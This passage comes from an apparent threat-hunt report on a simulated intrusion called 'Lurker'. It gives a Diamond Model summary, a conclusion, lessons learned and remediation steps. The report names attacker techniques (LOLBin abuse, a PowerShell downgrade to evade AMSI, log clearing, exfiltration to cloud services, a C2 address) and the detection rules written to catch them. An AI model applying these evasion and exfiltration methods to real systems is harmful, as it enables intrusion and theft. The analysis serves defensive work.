| **Adversary**      | - Likely a hands-on-keyboard threat actor or red team simulation using stealthy, multi-stage execution.<br>- Demonstrated knowledge of LOLBins, evasion tactics, and lateral movement.                                                   |
| **Infrastructure** | - External command & control via cloud services: `drive.google.com`, `dropbox.com`, `pastebin.com`, `104.22.69.199`.<br>- Delivery and execution through living-off-the-land binaries (`bitsadmin.exe`, `mshta.exe`, `wevtutil.exe`).    |
| **Capability**     | - PowerShell scripts with execution policy bypass and version downgrade for AMSI evasion.<br>- Recon tools (`net group`), ADS payloads, scheduled tasks, and registry persistence.<br>- Data exfiltration over alternative web channels. |
| **Victim**         | - Initial: `michaelvm` (entry point)<br>- Lateral: `centralsrvr`<br>- Targeted files: `QuarterlyCryptoHoldings.docx` on both machines<br>- Sensitive folder paths and scheduled tasks abused for persistence and access.                 |
---
## 💡 Key Relationships:
- Adversary used capability (PowerShell, LOLBins, recon, persistence) on victim (michaelvm, then centralsrvr)

- Adversary leveraged infrastructure (public cloud services + native tools) to exfiltrate data

- Capability enabled movement from initial compromise to expansion and cleanup

---

## ✅ Conclusion

The Lurker threat scenario exposed a stealthy multi-phase intrusion that began with the abuse of PowerShell and native Windows tools and evolved into a targeted data exfiltration campaign. The adversary executed with precision, leveraging legitimate binaries (LOLBins), social engineering payloads, registry and scheduled task persistence, and evasion techniques such as PowerShell version downgrades and event log clearing.

Through forensic analysis of process events, file reads, registry changes, and network activity, we successfully reconstructed the adversary’s kill chain across two compromised systems: michaelvm and centralsrvr.

---

## 🧠 Lessons Learned
- **Initial Access Often Mimics Legitimate Use**
  
 PowerShell activity from user folders with policy bypass flags should raise alerts even when they look routine.

- **LOLBin Abuse Is a Persistent Risk**

 Adversaries increasingly favor native tools (bitsadmin, mshta, wevtutil) to avoid detection by EDRs.

- **Persistence Tactics Are Layered**

 Registry keys and scheduled tasks were both used, ensuring the attacker maintained control across reboots.

- **Cloud Services Can Be Used for Exfiltration**

 Dropbox, Google Drive, and Pastebin were all leveraged for outbound data transfers, evading traditional filters.

- **Downgrade Attacks Undermine Modern Logging**

 PowerShell downgrade to Version 2 disabled script block logging and AMSI defenses.

- **Cleaning Logs ≠ Cleaning Up**

 Even though logs were cleared, timestamps and forensic remnants allowed a full attack reconstruction.

---

## 🛡 Remedial Actions
1. **Enhance PowerShell Monitoring**

- Enforce Constrained Language Mode

- Block execution of PowerShell v2 where possible

- Enable deep script block logging and central collection

2. **Detect and Block LOLBin Abuse**

- Alert on uncommon use of mshta.exe, bitsadmin.exe, and wevtutil.exe

- Use allow-listing to limit legitimate LOLBin usage

3. **Harden Persistence Defenses**

- Monitor HKCU\Software\Microsoft\Windows\CurrentVersion\Run

- Detect suspicious scheduled task creation by non-admin users

4. **Restrict Outbound Access to Known Cloud Services**

- Block access to file-sharing platforms not explicitly approved (e.g., Dropbox, Pastebin)

- Use CASB or DLP to inspect cloud-bound traffic

5. **Implement Lateral Movement Protections**

- Audit schtasks.exe usage with remote /S flag

- Require MFA and remove excessive admin privileges

6. **Automate Log Integrity Verification**

- Set alerts for wevtutil cl activity

- Forward logs to a secure, remote SIEM that is tamper-resistant
